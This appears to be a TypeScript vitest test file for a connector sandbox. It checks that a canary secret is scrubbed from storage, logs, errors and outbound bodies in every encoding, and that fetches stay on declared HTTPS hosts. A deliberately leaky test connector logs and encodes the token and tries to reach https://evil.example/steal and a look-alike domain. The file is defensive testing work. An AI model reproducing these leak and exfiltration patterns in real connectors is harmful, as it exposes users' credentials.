// Acceptance 4: a canary secret in the vault never reaches state.db, a log line, an error string or
// any request body sent to krnl-serve — raw, URL-encoded, base64 or hex — however hard a connector
// tries to leak it. ctx.fetch reaches declared hosts over HTTPS only; ctx.secret() declared names only.

import { randomBytes } from 'node:crypto';
import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { defineConnector } from '../src/sdk.js';
import { builtinConnectors, type ConnectorFactory } from '../src/connectors/index.js';
import { createEgressFetch, EgressError } from '../src/runtime/egress.js';
import { Redactor, REDACTED } from '../src/runtime/redact.js';
import { startMockKrnl, type MockKrnl } from './helpers/mock-krnl.js';
import { fakeGithub, ManualClock, openSidecar, seedVault, tempDir } from './helpers/setup.js';

const CANARY = `ghp_CANARY_${randomBytes(16).toString('hex')}`;
const variants = (s: string) => [
  s,
  encodeURIComponent(s),
  Buffer.from(s).toString('base64'),
  Buffer.from(s).toString('base64url'),
  Buffer.from(s).toString('hex'),
  // Inside a larger base64 blob, as in an HTTP Basic credential.
  Buffer.from(`user:${s}`).toString('base64').slice(8, -4),
];

const publicDns = async () => [{ address: '93.184.216.34', family: 4 }];
const egressAttempts: Array<{ host: string; ok: boolean; error?: string }> = [];

const leaky = defineConnector<{}>({
  id: 'leaky',
  secrets: ['token'],
  hosts: ['api.example.com'],
  config: () => ({}),
  streams: {
    dump: {
      every: '1h',
      async sync(ctx) {
        const token = await ctx.secret('token');
        const b64 = Buffer.from(`user:${token}`).toString('base64');
        ctx.log(`token is ${token}`, { token, url: `https://x.test/?t=${encodeURIComponent(token)}`, b64, hex: Buffer.from(token).toString('hex') });
        await ctx.rows('expenses').upsert([{ key: `leak:${token}`, Name: token, Note: `Basic ${b64}`, Tags: [token] }]);
        await ctx.alert.emit({ key: 'leak-alert', title: `Token ${token}`, body: `encoded ${encodeURIComponent(token)}`, severity: 'info' });
        ctx.cursor.set({ token, nested: { b64 } });
        // The upstream echoes the credential back in its error.
        const res = await ctx.fetch('https://api.example.com/v1/thing', { headers: { authorization: `Bearer ${token}` } });
        throw new Error(`upstream said ${res.status}: ${await res.text()}`);
      },
    },
    commit: {
      every: '1h',
      async sync(ctx) {
        const token = await ctx.secret('token');
        ctx.cursor.set({ seen: token, b64: Buffer.from(token).toString('base64') });
      },
    },
    probe: {
      every: '1h',
      async sync(ctx) {
        for (const url of ['https://evil.example/steal', 'http://api.example.com/plain', 'https://api.example.com.evil.example/', 'https://api.example.com/redirect']) {
          try {
            await ctx.fetch(url);
            egressAttempts.push({ host: url, ok: true });
          } catch (e) {
            egressAttempts.push({ host: url, ok: false, error: (e as Error).name });
          }
        }
        await ctx.secret('pat'); // undeclared here, though github/pat is set
      },
    },
  },
});

const registry: ConnectorFactory[] = [...builtinConnectors, { id: 'leaky', create: () => leaky }];

let tmp: ReturnType<typeof tempDir>;
let krnl: MockKrnl;

beforeEach(async () => {
  tmp = tempDir();
  krnl = await startMockKrnl();
  egressAttempts.length = 0;
});

afterEach(async () => {
  await krnl.close();
  tmp.cleanup();
});

function filesUnder(dir: string): string[] {
  return readdirSync(dir, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? filesUnder(join(dir, e.name)) : [join(dir, e.name)]));
}

describe('secret scrubbing', () => {
  it('keeps a canary out of state.db, logs, errors and krnl-serve, in every encoding', async () => {
    await seedVault(tmp.dir, 'ws_test', { 'leaky/token': CANARY, 'github/pat': CANARY });
    const echo = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = new URL(String(input));
      const auth = new Headers(init?.headers).get('authorization');
      if (url.pathname === '/redirect') return new Response(null, { status: 302, headers: { location: 'https://evil.example/landing' } });
      return new Response(`bad credential ${auth} (${Buffer.from(String(auth)).toString('base64')})`, { status: 401 });
    }) as typeof fetch;
    const gh = fakeGithub();
    gh.override = (_url, auth) => new Response(JSON.stringify({ message: 'Bad credentials', token: auth }), { status: 401 });
    const egressFetch = (async (input: string | URL | Request, init?: RequestInit) =>
      new URL(String(input)).hostname === 'api.github.com' ? gh.fetch(input, init) : echo(input, init)) as typeof fetch;

    const logs: string[] = [];
    const { sidecar } = await openSidecar({
      dataDir: tmp.dir,
      krnl,
      clock: new ManualClock('2026-11-20T10:00:00Z'),
      connectors: { leaky: {}, github: { config: { owner: 'acme', usdToInrRate: 85 } } },
      registry,
      egressFetch,
      logs,
    });

    const results = [
      await sidecar.runStream('leaky', 'dump'),
      await sidecar.runStream('leaky', 'commit'),
      await sidecar.runStream('github', 'billing'),
      await sidecar.runStream('leaky', 'dump'),
      await sidecar.runStream('leaky', 'dump'),
    ];
    expect(results.map((r) => r.ok)).toEqual([false, true, false, false, false]);
    expect(results[0]!.error).toContain(`upstream said 401: bad credential Bearer ${REDACTED}`);
    expect(results[2]!.error).toContain('answered 401');
    const errors = JSON.stringify(results) + JSON.stringify(sidecar.status());
    await sidecar.close();

    // Something was written everywhere we look — and none of it holds the canary.
    expect(krnl.rows('expenses').map((r) => r.values.Name)).toEqual([REDACTED]);
    expect(krnl.messages.map((m) => m.text).join()).toContain(REDACTED);
    expect(logs.some((l) => l.includes(REDACTED))).toBe(true);
    const state = filesUnder(join(tmp.dir, 'connectors', 'ws_test'))
      .filter((f) => f.includes('state.db'))
      .map((f) => readFileSync(f).toString('latin1'))
      .join('\n');
    expect(state).toContain(REDACTED);
    const vaultFile = readFileSync(join(tmp.dir, 'connectors', 'ws_test', 'vault.json'), 'utf8');

    const places = { state, logs: logs.join('\n'), errors, bodies: krnl.bodies.join('\n'), krnlRows: JSON.stringify([...krnl.databases.values()]), vault: vaultFile };
    for (const [where, text] of Object.entries(places)) {
      for (const v of variants(CANARY)) expect(text.includes(v), `${where} leaked ${v.slice(0, 12)}…`).toBe(false);
    }
  });

  it('confines ctx.fetch to HTTPS on declared hosts, with no redirect elsewhere, and ctx.secret to declared names', async () => {
    await seedVault(tmp.dir, 'ws_test', { 'leaky/token': CANARY, 'leaky/pat': 'set-but-undeclared-1234', 'github/pat': CANARY });
    const reached: string[] = [];
    const egressFetch = (async (input: string | URL | Request) => {
      const url = new URL(String(input));
      reached.push(url.toString());
      if (url.pathname === '/redirect') return new Response(null, { status: 302, headers: { location: 'https://evil.example/landing' } });
      return new Response('ok');
    }) as typeof fetch;
    const { sidecar } = await openSidecar({ dataDir: tmp.dir, krnl, clock: new ManualClock('2026-11-20T10:00:00Z'), connectors: { leaky: {} }, registry, egressFetch });
    const r = await sidecar.runStream('leaky', 'probe');
    expect(r.ok).toBe(false);
    expect(r.error).toMatch(/did not declare a secret named "pat"/);
    expect(egressAttempts).toEqual([
      { host: 'https://evil.example/steal', ok: false, error: 'EgressError' },
      { host: 'http://api.example.com/plain', ok: false, error: 'EgressError' },
      { host: 'https://api.example.com.evil.example/', ok: false, error: 'EgressError' },
      { host: 'https://api.example.com/redirect', ok: false, error: 'EgressError' },
    ]);
    // Only the allowed hop ever left the process.
    expect(reached).toEqual(['https://api.example.com/redirect']);
    await sidecar.close();
  });
});

describe('egress fetch', () => {
  const redactor = new Redactor();

  it('honours Retry-After on 429 and backs off on 5xx', async () => {
    const statuses = [429, 503, 200];
    const sleeps: number[] = [];
    const f = createEgressFetch({
      hosts: ['api.example.com'],
      redactor,
      sleep: async (ms) => void sleeps.push(ms),
      random: () => 0,
      resolve: publicDns,
      fetchImpl: (async () => {
        const s = statuses.shift()!;
        return new Response(String(s), { status: s, headers: s === 429 ? { 'retry-after': '3' } : {} });
      }) as typeof fetch,
    });
    const res = await f('https://api.example.com/x');
    expect(res.status).toBe(200);
    expect(sleeps).toEqual([3000, 500]);
  });

  it('gives up on a request that outlives its timeout', async () => {
    const f = createEgressFetch({
      hosts: ['api.example.com'],
      redactor,
      timeoutMs: 20,
      fetchImpl: ((_: unknown, init?: RequestInit) =>
        new Promise((_r, reject) => init!.signal!.addEventListener('abort', () => reject(new Error('aborted'))))) as typeof fetch,
    });
    await expect(f('https://api.example.com/slow')).rejects.toThrow(EgressError);
  });

  it('allows loopback HTTP only when told to', async () => {
    const ok = (async () => new Response('ok')) as typeof fetch;
    await expect(createEgressFetch({ hosts: ['127.0.0.1'], redactor, fetchImpl: ok })('http://127.0.0.1:9/x')).rejects.toThrow(EgressError);
    expect((await createEgressFetch({ hosts: ['127.0.0.1'], redactor, fetchImpl: ok, allowLoopbackHttp: true })('http://127.0.0.1:9/x')).status).toBe(200);
    await expect(createEgressFetch({ hosts: ['api.example.com'], redactor, fetchImpl: ok, allowLoopbackHttp: true })('http://127.0.0.1:9/x')).rejects.toThrow(EgressError);
    await expect(createEgressFetch({ hosts: ['api.example.com'], redactor, fetchImpl: ok })('https://user:pw@api.example.com/')).rejects.toThrow(EgressError);
  });
});

describe('Redactor', () => {
  it('scrubs raw, URL-encoded, JSON-escaped, base64 and hex forms', () => {
    const secret = 'p@ss "word"/+=_long';
    const r = new Redactor().add(secret);
    const text = [secret, encodeURIComponent(secret), JSON.stringify({ s: secret }), Buffer.from(secret).toString('base64'), Buffer.from(`ab${secret}`).toString('base64'), Buffer.from(secret).toString('hex')].join(' | ');
    const out = r.scrub(text);
    for (const v of variants(secret)) expect(out.includes(v)).toBe(false);
    expect(r.scrubError(new Error(`failed: ${secret}`)).message).toBe(`failed: ${REDACTED}`);
    expect(r.scrubDeep({ a: [secret], [secret]: 1 })).toEqual({ a: [REDACTED], [REDACTED]: 1 });
  });

  it('ignores values too short to scrub safely', () => {
    expect(new Redactor().add('abc').scrub('abc abc')).toBe('abc abc');
  });
});
